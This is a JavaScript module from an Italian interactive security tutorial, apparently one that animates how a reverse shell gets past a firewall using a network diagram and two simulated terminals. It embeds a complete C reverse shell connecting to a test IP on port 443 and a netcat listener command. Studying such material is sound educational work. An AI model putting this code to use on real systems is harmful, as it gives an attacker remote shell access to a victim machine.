/* 05 · Reverse shell: schema di rete + due terminali + le 4 chiamate in C */
(function () {
  const cv = V.$('#netCanvas'), termA = V.$('#termA'), termB = V.$('#termB'), code = V.$('#revCode'), runBtn = V.$('#netRun');
  const CODE = `// reverse shell — esempio didattico, 203.0.113.5 è un IP di test
int s = socket(AF_INET, SOCK_STREAM, 0);      // 1. crea il socket
struct sockaddr_in a;
a.sin_family = AF_INET;
a.sin_port   = htons(443);                    //    porta 443: sembra traffico web
inet_pton(AF_INET, "203.0.113.5", &a.sin_addr);
connect(s, (struct sockaddr*)&a, sizeof(a));  // 2. è la vittima che chiama

dup2(s, 0); dup2(s, 1); dup2(s, 2);           // 3. input/output → socket
execve("/bin/sh", NULL, NULL);                // 4. avvia la shell`;
  code.innerHTML = V.hi(CODE, 'c');

  const A = [['$ nc -lvnp 443', 'p'], ['in ascolto su [any] 443 ...', 'd'], ['', 'd', 2000], ['connessione da 10.0.0.42:51044', 'c'], ['$ id', 'p'], ['uid=1000(www-data) gid=1000', 'd']];
  const B = [['$ ./revshell', 'p'], ['[+] socket()  -> fd 3', 'd'], ['[+] connect() 203.0.113.5:443', 'c', 1600], ['[+] dup2() 0,1,2 -> 3', 'd'], ['[+] execve("/bin/sh")', 'e'], ['# ', 'p']];
  let anim = null;

  function typeInto(el, lines, done) {
    el.innerHTML = ''; let i = 0;
    function nextLine() {
      if (i >= lines.length) { done && done(); return; }
      const [txt, cls, wait] = lines[i]; i++;
      const span = document.createElement('span'); span.className = cls; el.appendChild(span); el.appendChild(document.createTextNode('\n'));
      let j = 0;
      const t = setInterval(() => { span.textContent = txt.slice(0, ++j); if (j >= txt.length) { clearInterval(t); setTimeout(nextLine, wait || 220); } }, 16);
      if (!txt) { clearInterval(t); setTimeout(nextLine, wait || 220); }
    }
    nextLine();
  }
  function run() {
    runBtn.disabled = true; anim = { t: 0 };
    typeInto(termB, B);
    setTimeout(() => typeInto(termA, A, () => { runBtn.disabled = false; }), 900);
  }
  runBtn.addEventListener('click', run);

  function roundRect(ctx, x, y, w, h, r) { ctx.beginPath(); ctx.moveTo(x + r, y); ctx.arcTo(x + w, y, x + w, y + h, r); ctx.arcTo(x + w, y + h, x, y + h, r); ctx.arcTo(x, y + h, x, y, r); ctx.arcTo(x, y, x + w, y, r); ctx.closePath(); }
  function box(ctx, x, y, w, h, label, sub, col) {
    ctx.strokeStyle = `rgba(${col},.6)`; ctx.fillStyle = `rgba(${col},.08)`; roundRect(ctx, x - w / 2, y - h / 2, w, h, 8); ctx.fill(); ctx.stroke();
    ctx.fillStyle = `rgb(${col})`; ctx.textAlign = 'center'; ctx.font = '700 13px "JetBrains Mono",monospace'; ctx.fillText(label, x, y - 2);
    ctx.fillStyle = 'rgba(136,147,160,.9)'; ctx.font = '10px "JetBrains Mono",monospace'; ctx.fillText(sub, x, y + 15);
  }
  function draw(dt) {
    const { ctx, w, h } = V.fit2D(cv, 2);
    ctx.clearRect(0, 0, w, h);
    if (anim) anim.t += dt;
    const vert = w < 520;
    const bw = vert ? w * 0.6 : w * 0.26, bh = 54;
    const vx = vert ? w / 2 : w * 0.17, vy = vert ? h * 0.2 : h * 0.5;
    const ax = vert ? w / 2 : w * 0.83, ay = vert ? h * 0.8 : h * 0.5;
    const fx = vert ? w / 2 : w * 0.5, fy = vert ? h * 0.5 : h * 0.5;
    // firewall
    ctx.strokeStyle = 'rgba(255,179,71,.5)'; ctx.setLineDash([5, 5]);
    ctx.beginPath(); if (vert) { ctx.moveTo(w * 0.1, fy); ctx.lineTo(w * 0.9, fy); } else { ctx.moveTo(fx, h * 0.12); ctx.lineTo(fx, h * 0.88); } ctx.stroke(); ctx.setLineDash([]);
    ctx.fillStyle = 'rgba(255,179,71,.8)'; ctx.textAlign = 'center'; ctx.font = '10px "JetBrains Mono",monospace';
    ctx.fillText('FIREWALL', fx, vert ? fy - 8 : h * 0.1);
    // connessione in uscita (permessa) — animata quando attiva
    const prog = anim ? V.clamp((anim.t - 1) / 1.4, 0, 1) : 0;
    ctx.strokeStyle = prog > 0 ? 'rgba(64,255,158,.8)' : 'rgba(64,255,158,.25)'; ctx.lineWidth = 2;
    ctx.beginPath(); ctx.moveTo(vx, vy); ctx.lineTo(ax, ay); ctx.stroke(); ctx.lineWidth = 1;
    if (prog > 0 && prog < 1) { const px = vx + (ax - vx) * prog, py = vy + (ay - vy) * prog; const g = ctx.createRadialGradient(px, py, 0, px, py, 10); g.addColorStop(0, '#40ff9e'); g.addColorStop(1, 'rgba(64,255,158,0)'); ctx.fillStyle = g; ctx.beginPath(); ctx.arc(px, py, 10, 0, Math.PI * 2); ctx.fill(); }
    // etichetta connessione
    ctx.fillStyle = 'rgba(64,255,158,.9)'; ctx.font = '10px "JetBrains Mono",monospace';
    ctx.fillText('connessione in USCITA → :443  (permessa)', (vx + ax) / 2, (vy + ay) / 2 - 10);
    // shell che torna
    if (prog >= 1) { ctx.fillStyle = 'rgba(82,184,255,.9)'; ctx.fillText('shell ← ← ←', (vx + ax) / 2, (vy + ay) / 2 + 16); }
    // tentativo in entrata (bloccato)
    ctx.strokeStyle = 'rgba(255,77,94,.4)'; ctx.setLineDash([4, 4]);
    if (!vert) { ctx.beginPath(); ctx.moveTo(ax, ay + 40); ctx.lineTo(fx + 10, ay + 40); ctx.stroke(); ctx.fillStyle = '#ff4d5e'; ctx.fillText('✕ entrata bloccata', (ax + fx) / 2, ay + 56); }
    ctx.setLineDash([]);
    box(ctx, vx, vy, bw, bh, 'VITTIMA', '10.0.0.42', '64,255,158');
    box(ctx, ax, ay, bw, bh, 'ATTACCANTE', '203.0.113.5 :443', '255,77,94');
    ctx.textAlign = 'left';
  }
  V.register({ el: V.$('#revshell'), init() { typeInto(termA, [['$ nc -lvnp 443', 'p'], ['in ascolto su [any] 443 ...', 'd']]); termB.textContent = '$ _'; }, update: draw });
})();
